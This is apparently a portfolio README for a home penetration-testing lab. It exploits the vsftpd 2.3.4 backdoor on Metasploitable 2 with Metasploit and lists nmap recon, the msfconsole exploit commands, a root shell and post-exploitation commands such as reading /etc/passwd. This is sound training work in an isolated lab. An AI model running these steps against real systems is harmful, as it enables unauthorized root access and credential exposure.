# 🛡️ Ethical Hacking Lab: Exploiting vsftpd 2.3.4 with Metasploit

## Overview

This project demonstrates a successful penetration test conducted in a controlled home lab environment using Metasploit Framework against a vulnerable FTP service (vsftpd 2.3.4) on Metasploitable 2. It showcases my ability to perform reconnaissance, exploit known vulnerabilities, gain shell access, and document findings professionally.

> ⚠️ **Disclaimer**: This project is for educational and ethical purposes only. All testing was performed in an isolated lab with intentionally vulnerable systems. Do not attempt these techniques on unauthorized networks or systems.

---

## 🧪 Lab Setup

- **Host Machine**: Windows 11
- **Virtualization**: VirtualBox
- **Attacker VM**: Kali Linux (msfconsole pre-installed)
- **Target VM**: Metasploitable 2
- **Network Mode**: Host-Only Adapter
- **Target IP**: `192.168.163.128`
- **Attacker IP**: `192.168.163.129`

---

## 🔍 Reconnaissance

Used Nmap to identify open ports and services:

```bash
nmap -sV -O 192.168.163.128

Key Findings:
- FTP (vsftpd 2.3.4) – Port 21
- SSH (OpenSSH 4.7p1) – Port 22
- Samba (smbd 3.X) – Ports 139/445
- Apache Tomcat – Port 8180
- Bindshell – Port 1524

 Exploitation
Target: vsftpd 2.3.4 Backdoor
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST 192.168.163.128
set RPORT 21
exploit
\

Result:
- Exploit succeeded
- Root shell access gained (uid=0(root))
- Shell session opened:
192.168.163.129:33913 -> 192.168.163.128:6200

Post-Exploitation
Commands executed:
whoami
uname -a
cat /etc/passwd
ls -la /home

Observations:
- Full root access confirmed
- System running Linux kernel 2.6.x
- Multiple user accounts exposed
- Potential for lateral movement

📘 Lessons Learned
- Metasploit simplifies exploit execution and payload delivery
- Nmap is essential for service fingerprinting
- Even basic vulnerabilities can lead to full system compromise
- Documentation is key for reproducibility and professionalism

🚀 Next Steps
- Exploit Samba and Tomcat services
- Automate attack chains with resource scripts
- Build a penetration testing playbook
- Expand lab to include Windows targets and Active Directory




